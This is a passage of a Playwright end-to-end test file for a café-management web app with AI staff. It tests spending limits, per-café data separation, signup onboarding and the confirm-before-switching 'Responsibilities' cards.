  await expect(row).toContainText("$7.50 of $7.50 used (AI $7.50 · Computer $0 · Meetings $0)");
  await row.getByRole("button", { name: "Weekly limit", exact: true }).click();
  const save = row.getByRole("button", { name: "Save limit" });
  const limit = row.getByLabel("Weekly limit ($)");
  await limit.fill("11");
  expect(await limit.evaluate(field => field.validity.valid)).toBe(false);
  await limit.fill("9");
  await noHorizontalScroll(adminPage);
  await adminShot("admin-limits");
  await save.click();
  await expect(row).toContainText("Running");
  await expect(row).toContainText("$7.50 of $9 used");
  await teamBecomes("active");
  await page.reload();
  await expect(page.locator(".aui-composer-root textarea")).toBeEnabled({ timeout: 60_000 });
  await expect(banner).toHaveCount(0);
  await page.goto(url() + "/");
  await expect(banner).toContainText("Your café has used 83% of this week's usage", { timeout: 60_000 });
  await adminPage.context().close();

  // The same account later opens the same café, and the first owner still sees their own.
  const [opened, first] = await Promise.all([{ email, password }, { email: ownerEmail, password: ownerPassword }].map(async login => {
    const bearer = await token(login);
    return { business: (await read(bearer, "/api/workspace")).business, team: (await read(bearer, "/api/workforce")).employees,
      conversations: (await read(bearer, "/api/managed-conversations")).conversations };
  }));
  expect(opened.business).toMatchObject({ name: "River Street Coffee", timezone: "America/Chicago" });
  expect(first.business).toMatchObject({ name: "Harbor Quay Café" });
  // Neither café has any of the other's employees or conversations.
  for (const key of ["team", "conversations"]) {
    const ids = opened[key].map(row => row.id);
    expect(ids.length).toBeGreaterThan(0);
    expect(first[key].length).toBeGreaterThan(0);
    expect(first[key].filter(row => ids.includes(row.id))).toEqual([]);
  }
});

test("an account that signed up before the address was asked for adds it and opens its café", async ({ page, request }, testInfo) => {
  const email = "earlier-" + testInfo.project.name + "@fixture.test", password = "a-new-password-1";
  const openHours = Object.fromEntries(["mon", "tue", "wed", "thu", "fri", "sat", "sun"].map(day => [day, [["07:00", "17:00"]]]));
  await request.post(process.env.OWNER_APP_SUPABASE + "/auth/v1/signup?redirect_to=" + encodeURIComponent(url()), { data: { email, password,
    data: { cafe: { name: "Earlier Coffee", city: "Chicago", region: "Illinois", timezone: "America/Chicago", sharesLessons: false, openHours } } } });
  await page.goto(process.env.OWNER_APP_SUPABASE + "/auth/v1/verify?email=" + encodeURIComponent(email));
  await expect(page.getByRole("heading", { name: "Tell us about your café" })).toBeVisible({ timeout: 30_000 });
  await expect(page.locator(".form-error")).toHaveCount(0);
  await expect(page.getByLabel("Café name")).toHaveValue("Earlier Coffee");
  await expect(page.getByLabel("Monday opens")).toHaveValue("07:00");
  await page.getByLabel("Street address").fill("12 River St");
  await page.getByLabel("ZIP code").fill("60601");
  await page.getByRole("button", { name: "Open my café" }).click();
  await expect(page.getByRole("dialog", { name: "Waiting for admin approval" })).toContainText("Earlier Coffee", { timeout: 30_000 });
});

test("an account without a café is asked for its details", async ({ page, request }, testInfo) => {
  const email = "no-cafe-" + testInfo.project.name + "@fixture.test", password = "a-new-password-1";
  await request.post(process.env.OWNER_APP_SUPABASE + "/auth/v1/signup?redirect_to=" + encodeURIComponent(url()), { data: { email, password } });
  await page.goto(process.env.OWNER_APP_SUPABASE + "/auth/v1/verify?email=" + encodeURIComponent(email));
  await expect(page.getByRole("heading", { name: "Tell us about your café" })).toBeVisible({ timeout: 30_000 });
  await page.screenshot({ path: path.join(shots, "no-cafe-" + testInfo.project.name + ".png"), fullPage: true });
  await noHorizontalScroll(page);
  await page.getByRole("button", { name: "Sign out" }).click();
  await expect(page.getByRole("heading", { name: "Welcome back" })).toBeVisible();
});

test("Responsibilities: cards start off, ask before a switch, show how they work, and sit two a row on a phone", async ({ page, request }, testInfo) => {
  const login = await request.post(process.env.OWNER_APP_SUPABASE + "/auth/v1/token?grant_type=password", { data: { email: ownerEmail, password: ownerPassword } });
  const { access_token: bearer } = await login.json();
  const team = await (await request.get(url() + "/api/workforce", { headers: { Authorization: "Bearer " + bearer } })).json();
  const alex = team.employees.find(e => e.name === "Alex");
  await signIn(page);
  await page.goto(url() + "/#employee-" + alex.id);
  await page.getByRole("button", { name: /^Responsibilities/ }).click();
  await expect(page.getByRole("heading", { name: "Responsibilities" })).toBeVisible();
  const instagram = page.locator("section", { has: page.locator(".group-h", { hasText: "Instagram" }) });
  await expect(instagram.locator(".duty-tile")).toHaveCount(8);
  await expect(page.locator('[role="switch"][aria-checked="true"]')).toHaveCount(0);
  await noHorizontalScroll(page);
  // Two cards a row on a phone, more on a wide screen.
  const [first, second] = await Promise.all([0, 1].map(i => instagram.locator(".duty-tile").nth(i).boundingBox()));
  expect(Math.abs(first.y - second.y)).toBeLessThan(2);
  const tap = await instagram.locator(".duty-tile").first().locator('[role="switch"]').boundingBox();
  expect(tap.height).toBeGreaterThanOrEqual(28);
  // Every card of the library shows its price as a discount. What is included, and what the owner adds, has none.
  const cards = page.locator('.duty-tile:has([role="switch"])', { hasNotText: "Your own" }), prices = page.locator(".duty-tile .duty-price");
  await expect(prices).toHaveCount(await cards.count());
  await expect(prices.first()).toContainText("Price $5, free now");
  await expect(prices.first().locator("s")).toHaveText("$5");
  await expect(prices.first().locator("s")).toHaveCSS("text-decoration-line", "line-through");
  await expect(page.locator(".duty-tile", { hasText: "Included" }).locator(".duty-price")).toHaveCount(0);
  await expect(page.locator(".duty-new .duty-price")).toHaveCount(0);
  await capture(page, "responsibilities", testInfo);
  await page.screenshot({ path: path.join(shots, `${testInfo.project.name}-responsibilities-full.png`), fullPage: true });
  await page.emulateMedia({ colorScheme: "dark" });
  await capture(page, "responsibilities-dark", testInfo);
  await page.emulateMedia({ colorScheme: "light" });

  // Every switch asks first; Cancel leaves it off.
  const card = page.locator('.duty-tile[data-card="AICAFE:swipe-through-post"]');
  await card.getByRole("switch").click();
  const confirm = page.getByRole("alertdialog");
  await expect(confirm).toContainText("Are you sure?");
  await expect(confirm.getByRole("button", { name: "Switch on" })).toBeInViewport();
  await capture(page, "responsibilities-confirm", testInfo);
  await confirm.getByRole("button", { name: "Cancel" }).click();
  await expect(card.getByRole("switch")).toHaveAttribute("aria-checked", "false");
  // Keyboard focus goes back to the switch that opened it, by Cancel or by Escape.
  await expect(card.getByRole("switch")).toBeFocused();
  await card.getByRole("switch").press("Enter");
  await expect(page.getByRole("alertdialog")).toBeVisible();
  await page.keyboard.press("Escape");
  await expect(page.getByRole("alertdialog")).toHaveCount(0);
  await expect(card.getByRole("switch")).toBeFocused();
  await card.getByRole("switch").click();
  await page.getByRole("alertdialog").getByRole("button", { name: "Switch on" }).click();
  await expect(page.locator('.duty-tile.on[data-card="AICAFE:swipe-through-post"] [role="switch"]')).toHaveAttribute("aria-checked", "true");
  await capture(page, "responsibilities-on", testInfo);

  // Tapping a card shows how it works, in the employee's name, with a way to ask about it.
  await page.locator('.duty-tile[data-card="AICAFE:swipe-through-post"] .duty-open').click();
  await expect(page.getByRole("heading", { name: "Swipe-through photo post" })).toBeVisible();
  await expect(page.locator(".duty-steps li")).toHaveCount(3);
  await expect(page.locator(".duty-steps")).toContainText("Alex");
  await expect(page.getByRole("button", { name: "Ask Alex about it" })).toBeVisible();
  await expect(page.locator(".g-row", { hasText: "Price" })).toContainText("Price $5, free now");
  await capture(page, "responsibility-card", testInfo);
  await page.getByRole("switch").click();
  await page.getByRole("alertdialog").getByRole("button", { name: "Switch off" }).click();
  await expect(page.getByRole("switch")).toHaveAttribute("aria-checked", "false");

  // Add your own starts off.
  await page.goBack();
  await page.getByRole("button", { name: "Your own", exact: true }).click();
  await page.getByRole("button", { name: /Add your own/ }).click();
  // How often is a choice of its own, never read out of the words, so it can't be added without one.
  const ownTitle = "Regar las plantas " + testInfo.project.name;
  await page.getByLabel(/What should .* take on/).fill(ownTitle);
  await page.getByLabel("How you want it done").fill("Riega las plantas de la entrada.");
  await expect(page.getByRole("button", { name: "Add", exact: true })).toBeDisabled();
  await page.getByLabel("How often?").selectOption({ label: "Monday to Friday" });
  await capture(page, "responsibilities-add-own", testInfo);
  await page.getByRole("button", { name: "Add", exact: true }).click();
  await page.locator(".duty-tile", { hasText: ownTitle }).locator(".duty-open").click();
  await expect(page.getByText("Every Monday, Tuesday, Wednesday, Thursday and Friday.")).toBeVisible();
  await capture(page, "responsibility-own", testInfo);
  await page.goBack();
  await page.getByRole("button", { name: "Your own", exact: true }).click();
  await expect(page.locator('[role="switch"][aria-checked="true"]')).toHaveCount(0);

  // A card that is on shows its latest result under Doing now and on its own screen.
  const on = "AICAFE:slow-hour-offer";
  await page.goto(url() + "/#employee-" + alex.id + "/responsibilities");
  await page.reload();
  await page.locator(`.duty-tile[data-card="${on}"]`).getByRole("switch").click();
  await page.getByRole("alertdialog").getByRole("button", { name: "Switch on" }).click();
  await expect(page.locator(`.duty-tile.on[data-card="${on}"] [role="switch"]`)).toHaveAttribute("aria-checked", "true");
  const day = new Date(Date.now() - 86_400_000).toISOString().slice(0, 10);
  const result = "Tuesday 2 to 3 PM had 6 checks. A $1 off pastry with any drink brought 4 more in week one, and cost $9.";
  const posted = await request.post(url() + "/api/workforce/cafe-knowledge", { headers: { Authorization: "Bearer " + bearer }, data: {
    id: crypto.randomUUID(), subject: on + " " + day + " " + testInfo.project.name, topic: "Responsibility result", lesson: result,
    source: "Fixture check counts", conceptIds: [on], effectiveFrom: day, status: "confirmed" } });
  expect(posted.status()).toBe(201);
  await page.reload();
  await expect(page.locator(`.duty-tile.on[data-card="${on}"]`)).toContainText("Latest:");
  await capture(page, "responsibilities-on-with-result", testInfo);
  await page.locator(`.duty-tile[data-card="${on}"] .duty-open`).click();
  await expect(page.getByText(result).first()).toBeVisible();
  await page.screenshot({ path: path.join(shots, `${testInfo.project.name}-responsibility-card-on-full.png`), fullPage: true });
  await page.getByRole("switch").click();
  await page.getByRole("alertdialog").getByRole("button", { name: "Switch off" }).click();
  await expect(page.getByRole("switch")).toHaveAttribute("aria-checked", "false");

  // Every starter employee's library, in its own groups and colour.
  for (const name of ["Alex", "Leo", "Maya", "Olivia", "Luna"]) {
    const employee = team.employees.find(e => e.name === name);
    await page.goto(url() + "/#employee-" + employee.id + "/responsibilities");
    await expect(page.getByRole("heading", { name: "Responsibilities" })).toBeVisible();
    await expect(page.locator(".duty-tile").first()).toBeVisible();
    await expect(page.locator('[role="switch"][aria-checked="true"]')).toHaveCount(0);
    // Every card, included or from the library, shows its own example picture; only the owner's own use the plain one.
    const tiles = page.locator('.duty-tile[data-card^="AICAFE:"]:not([data-card^="AICAFE:own-"])');
    // What is included is there at once; the library follows when it is read.
    await expect(tiles.nth(5)).toBeVisible();
    expect(await tiles.locator(".duty-pic").count()).toBe(await tiles.count());
    await expect(tiles.locator('.duty-pic[data-picture="own"]')).toHaveCount(0);
    // Dropped loyalty and the doubled review replies job stay off the page.
    await expect(page.locator('[data-card="AICAFE:loyalty"], [data-card="AICAFE:reviews"]')).toHaveCount(0);
    if (name === "Alex") await expect(page.locator('[data-card="AICAFE:google-review-replies"]')).toHaveCount(1);
    await noHorizontalScroll(page);
    // The page scrolls inside the app, so take it a screen at a time.
    for (let part = 1; part <= 8; part++) {
      await page.waitForTimeout(250);
      await page.screenshot({ path: path.join(shots, `${testInfo.project.name}-responsibilities-${name.toLowerCase()}-${part}.png`) });
      const more = await page.evaluate(() => { const el = document.querySelector(".scroll"); if (!el || el.scrollTop + el.clientHeight >= el.scrollHeight - 2) return false; el.scrollBy(0, el.clientHeight - 80); return true; });
      if (!more) break;
    }
  }
});
